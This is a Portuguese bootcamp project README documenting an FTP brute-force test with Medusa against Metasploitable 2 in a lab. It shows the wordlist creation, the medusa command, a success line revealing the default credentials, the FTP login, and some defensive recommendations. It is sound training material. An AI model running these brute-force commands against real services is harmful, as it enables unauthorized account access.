
Entregar Projeto
# Estudo de Força Bruta com Medusa em Ambiente Controlado


## Projeto
Este projeto demonstra a aplicação prática de testes de utilizando a ferramenta **Medusa** em ambiente controlado, especificamente no **Metasploitable2**. 



 Utilizados
- **Sistema Atacante:** Kali Linux / CachyOS
- ** Alvo:** Metasploitable 2
- **Ferramenta : Medusa
- **Serviço Testado:** FTP (porta 21)

## Metodologia Aplicada

# 1. Descoberta de IPs
```bash
# No Kali Linux
ip a

# No Metasploitable 2 (credenciais: msfadmin/msfadmin)
ifconfig

criei wordlist 
echo -e "msfadmin\nroot\nadmin\nuser\nftp" > usuarios.txt

depois o ataque por esse comando
# Comando utilizado
medusa -h 192.168.56.179 -U usuarios.txt -P senhas.txt -M ftp -t 6

resultado

[SUCCESS] (FTP) Host: 192.168.56.79 User: msfadmin Password: msfadmin

assim acessei servidor 

ftp 192.168.56.179
# Usuário: msfadmin
# Senha: msfadmin

Durante a execução do projeto, enfrentei alguns desafios
Importância da paciência para interpretar mensagens de erro
Validação das wordlists para garantir eficiência no ataque

## Recomendações de Segurança

Baseado nos aprendizados, recomend0:
Utilizar senhas fortes e complexas
Implementar autenticação de dois fatores
Limitar tentativas de login
Monitorar logs de acesso
Manter sistemas atualizados

## Autor
Juscelino Moreira Da Silva
GitHub: @juscelinomoreira
Projeto desenvolvido para Bootcamp de Dio
